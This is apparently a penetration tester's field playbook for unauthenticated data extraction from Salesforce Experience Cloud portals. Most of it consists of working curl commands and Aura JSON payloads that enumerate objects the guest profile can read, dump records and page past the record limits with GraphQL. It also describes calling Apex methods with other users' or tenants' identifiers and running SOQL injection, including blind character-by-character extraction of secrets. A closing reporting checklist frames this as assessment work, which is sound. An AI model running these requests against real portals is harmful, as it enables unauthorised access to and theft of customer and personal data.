# Salesforce Experience Cloud Field Playbook

Target: public Salesforce Experience Cloud / Communities portals running on Aura (Lightning). All actions below assume unauthenticated access unless stated.

## Preconditions and constraints

| Item | Detail |
|---|---|
| Access level | Guest session on the community portal (no login) |
| Required tools | Burp Suite / mitmproxy (request capture + repeater), `curl`, AuraInspector (`npx aura-inspector`) |
| Host patterns | `*.my.site.com`, `*.my.salesforce-sites.com`, `*.my.salesforce.com`, `*.vf.force.com`, plus custom domains fronting Salesforce |
| Aura endpoints | `/aura`, `/s/sfsites/aura`, `/sfsites/aura`, optionally prefixed (`/partners/aura`, `/support/aura`) |
| Session handling | Omit `aura.token` to act as the guest user; authenticated requests carry a JWT in `aura.token` |
| Encoding | `message` must be URL-encoded — the Aura API errors on a raw `%` in a fully decoded `message` |
| Batch size | Salesforce accepts up to 250 actions per request; use ~100 to avoid oversized responses |
| Record cap | `getItems` returns at most 2,000 records; GraphQL paginates via cursors |
| Apex note | `apex://` methods run in system context unless the code enforces CRUD/FLS/sharing itself |

## Confirm the Aura endpoint

**When to use:** You have a candidate community URL and need to prove it is Aura-backed before sending crafted actions.

1. Send a POST to each candidate path with an invalid body.
2. Read the response for the `aura:invalidSession` error — that string confirms an Aura endpoint.
3. Repeat for prefixed variants (`/partners/aura`, `/support/aura`) if the base path 404s.

```
curl -sk -X POST 'https://TARGET.my.site.com/s/sfsites/aura' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'message=invalid&aura.context={"mode":"PRODUCTION","fwuid":"x","app":"siteforce:communityApp"}'
```

## Capture and replay Aura traffic

**When to use:** You need the site's own parameter set (context UID, app name, tokens) before testing any action.

1. Proxy the browser while browsing the portal as a guest.
2. Copy any POST to the Aura endpoint into a repeater.
3. Modify only the `message` parameter; leave `aura.context`, `aura.token`, and other params exactly as captured.
4. Keep `message` URL-encoded.
5. Expect `aura.context` to hold the framework UID and app name (`siteforce:communityApp` for Experience Cloud).

## Enumerate guest-readable objects

**When to use:** First step of any exposure assessment — establishes what the guest profile can touch.

1. POST the `getConfigData` action.
2. Read the `apiNamesToKeyPrefixes` key in the response.
3. Flag every name ending in `__c` (custom objects) as a high-value candidate for sensitive data.
4. Flag standard objects that typically hold PII (Account, Contact, Lead, Case, and similar).

```
{"actions":[{"id":"123;a","descriptor":"serviceComponent://ui.force.components.controllers.hostConfig.HostConfigController/ACTION$getConfigData","callingDescriptor":"UNKNOWN","params":{}}]}
```

## Read guest-readable records

**When to use:** You have candidate object API names and want actual record contents.

1. Send `getItems` with `entityNameOrId` set to a fuzzed object name.
2. Set `layoutType` to `FULL`, `pageSize` to `100`, `currentPage` to `0`, `sortBy` to `Name`.
3. Repeat across custom objects and PII-bearing standard objects.
4. To reach records hidden by the default sort, change `sortBy` to another field, or prefix it with `-` (for example `-Name`) to reverse the order — this surfaces rows the first ordering did not expose.
5. Cap expectation at 2,000 records per object.

```
{"actions":[{"id":"123;a","descriptor":"serviceComponent://ui.force.components.controllers.lists.selectableListDataProvider.SelectableListDataProviderController/ACTION$getItems","callingDescriptor":"UNKNOWN","params":{"entityNameOrId":"FUZZ","layoutType":"FULL","pageSize":100,"currentPage":0,"useTimeout":false,"getCount":false,"enableRowActions":false,"sortBy":"Name"}}]}
```

## Page past the 2,000-record limit with GraphQL

**When to use:** `getItems` truncates, or you want to measure exposure before downloading data.

1. Use the Aura GraphQL controller (`aura://RecordUiController/ACTION$executeGraphQL`), available to unauthenticated users by default.
2. Query only UI API-supported objects; it honors object permissions but supports introspection and cursor pagination beyond 2,000 rows.
3. Read `totalCount` first to size the exposure without transferring records.
4. Follow `pageInfo.endCursor` to walk every page; `hasNextPage` / `hasPreviousPage` mark the boundaries.
5. Swap `Account` for other permitted objects and add fields as needed.

```
{"actions":[{"id":"GraphQL","descriptor":"aura://RecordUiController/ACTION$executeGraphQL","callingDescriptor":"markup://forceCommunity:richText","params":{"queryInput":{"operationName":"accounts","query":"query+accounts+{uiapi+{query+{Account+{edges+{node+{+Name+{+value+}}}totalCount,pageInfo{endCursor,hasNextPage,hasPreviousPage}}}}}","variables":{}}},"version":"64.0","storable":true}]}
```

## Probe adjacent guest-reachable actions

**When to use:** You need to expand the exposed surface beyond record lists.

| Action | What to check |
|---|---|
| `ListViewPickerDataProviderController/ACTION$getInitialListViews` | Set `scope` to an object; a Record List component means `/s/recordlist/Default` may list records and possibly allow create/edit |
| `CMCAppController/ACTION$getAppBootstrapData` | Home URLs of objects and installed modules — often points at administrative pages |
| `apex://applauncher.LoginFormController/ACTION$getIsSelfRegistrationEnabled` | Whether self-registration is open |
| `apex://applauncher.LoginFormController/ACTION$getSelfRegistrationUrl` | Registration endpoint |

1. Fire each action as guest and record the responses.
2. If self-registration is enabled, create an account and re-run every guest check as that user — guest defaults are stricter, so the authenticated view is the wider one.

## Automate the guest audit

**When to use:** Broad or repeat engagements; manual action-by-action probing is slow.

1. Run AuraInspector against the site in guest context with `-u`.
2. For an authenticated view, save a captured authenticated Aura request and replay it with `-r`.
3. Export the action list and results for review.

```
npx aura-inspector -u https://TARGET.my.site.com
npx aura-inspector -r saved_authenticated_request.txt
```

## Call custom Apex methods

**When to use:** Component JS exposes controller/method names you want to invoke directly, possibly with attacker-controlled identifiers.

1. Recover controller and method names from component JavaScript such as `bootstrap.js`.
2. Build an `apex://` descriptor: `apex://ControllerName/ACTION$methodName`.
3. Supply parameters in `params` using the real parameter names.
4. Target methods that accept record IDs, names, or other identifiers, and substitute values belonging to other users or tenants.

```
{"actions":[{"id":"123;a","descriptor":"apex://ControllerName/ACTION$methodName","callingDescriptor":"UNKNOWN","params":{"paramName":"value"}}]}
```

## Recover Apex parameter signatures

**When to use:** You know the component name but not the parameter names or types of its Apex methods.

1. Request `/auraCmpDef` (same directory as `/aura`).
2. Send `aura.app=markup://siteforce:communityApp`.
3. Send the `_au` value taken from `aura.context`.
4. Send `_def=markup://c:<Component>`.
5. Read the returned parameter names and types.

```
curl -sk 'https://TARGET.my.site.com/s/sfsites/auraCmpDef?aura.app=markup://siteforce:communityApp&_au=AUID&_def=markup://c:ComponentName'
```

## Test Apex for missing enforcement

**When to use:** Any guest-reachable `@AuraEnabled` method that reads or writes data.

1. Assume Apex runs in system context — object and field permissions are not automatically applied, so the method must enforce them itself.
2. Check whether the class is declared `without sharing`; that also voids sharing rules.
3. Confirm the method actually enforces CRUD/FLS on the records it returns.
4. Pass identifiers belonging to other users and verify the response does not leak them.
5. Also enumerate the custom class directly for `with sharing` / `inherited sharing` / `without sharing` semantics before probing further.

## Detect SOQL injection

**When to use:** An Apex method builds a query by concatenating input (dynamic SOQL).

1. Identify candidate methods that accept search terms, filters, or sort fields.
2. Send a single quote `'` in the Apex action parameters and in site search fields; watch the Aura response for Apex query errors.
3. Compare a benign value against `' OR Name LIKE '%` (adapt the field name to the actual query) and check whether more records come back.
4. Treat a widened result set or a changed filter scope as confirmation.

Vulnerable pattern:

```
String query = 'SELECT Id, Name, Industry FROM Account WHERE Name LIKE \'%' + searchTerm + '%\'';
results = Database.query(query);
```

Injection effect — the WHERE clause becomes `Name LIKE '%' OR Name LIKE '%%'`, returning every record and stripping developer-added restrictions such as "public documents only".

## Blind SOQL injection via LIKE wildcards

**When to use:** Quote escaping is in place (`String.escapeSingleQuotes()`, bind variables) but input still lands inside a LIKE pattern, so quotes cannot break out.

1. Confirm the parameter is used as a LIKE pattern by comparing `%`, `_`, and runs of `_` against a random string — behavior differs only for LIKE semantics.
2. Treat the endpoint as a boolean oracle: match / no match.
3. Measure secret length by sending `_` patterns of growing length until the response flips.
4. Recover characters one position at a time by replacing a single `_` with each candidate character and observing which candidate returns a match.
5. Repeat per secret field.

```
' OR Name LIKE '%
%
_
___
```

## Injection test matrix

| Probe | Expectation if vulnerable |
|---|---|
| `'` | Apex query error / exception in Aura response |
| `' OR Name LIKE '%` | Full or widened record set returned |
| `%` in a LIKE parameter | Matches everything |
| `_` | Matches any single character |
| `____` | Matches any four-character value |
| Other record ID / name in an Apex parameter | Record from another owner returned |

## Reporting checklist

| Finding | Evidence to capture |
|---|---|
| Guest-readable object | `getConfigData` output naming the object |
| Guest-readable record | `getItems` or GraphQL response containing record data |
| Exposure size | GraphQL `totalCount` per object |
| Aura endpoint confirmation | `aura:invalidSession` response |
| Reachable Apex method | Descriptor, parameter set, response |
| Missing sharing enforcement | Record returned that the guest profile cannot read in the UI |
| SOQL injection | Request/response pair showing widened or errored query |
| Blind extraction | Oracle match/no-match transcript plus length and character derivation |
